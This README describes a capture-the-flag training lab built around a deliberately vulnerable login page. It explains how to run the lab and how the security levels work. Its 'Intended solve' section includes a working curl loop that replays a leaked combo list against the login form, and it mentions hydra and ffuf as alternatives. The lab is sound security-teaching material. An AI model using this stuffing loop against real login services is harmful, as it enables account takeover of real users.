# Lab 01 — Credential Stuffing

Vulnerable target for ZAP-LABS lab id `1`. Design doc:
[`docs/labs/lab-01-credential-stuffing.md`](../../docs/labs/lab-01-credential-stuffing.md).

A generic "CorpPortal" login. One employee (`j.reyes@corp.local`) reused a
password that also appears in a leaked breach dump — replay the dump against the
login form to log in as them and reveal the flag.

## Run locally
```bash
# option A — compose
docker compose -f docker-compose.dev.yml up --build
# option B — plain docker
docker build -t zaplabs/lab-01 .
docker run --rm -p 3000:3000 -e SEC_LEVEL=low -e FLAG='FLAG{demo}' zaplabs/lab-01
# option C — no docker (needs Node 20)
npm install && npm run dev
```
Open http://localhost:3000.

## Security levels (`SEC_LEVEL`)
| Level | Anti-automation |
|-------|-----------------|
| `low` | none — stuffing runs freely |
| `medium` | rate limit 10/min per IP on `/login` |
| `high` | rate limit + arithmetic CAPTCHA after 5 failures per IP |

## Intended solve
1. Grab the combo list: `curl http://localhost:3000/dump.txt -o dump.txt`
2. Stuff it, e.g. with a short loop:
   ```bash
   while IFS=: read -r u p; do
     code=$(curl -s -o /dev/null -w '%{http_code}' -c /tmp/c \
       --data-urlencode "email=$u" --data-urlencode "password=$p" \
       http://localhost:3000/login)
     [ "$code" = "302" ] && echo "HIT $u:$p" && break
   done < dump.txt
   ```
   (or `ffuf` / `hydra http-post-form`). On `medium` throttle to <=10/min; on
   `high` you must solve the CAPTCHA each round.
3. Log in with the hit → open `/dashboard` → copy the `FLAG{...}`.
4. Submit it back in ZAP-LABS.

The container only *reveals* the flag; ZAP-LABS validates it.
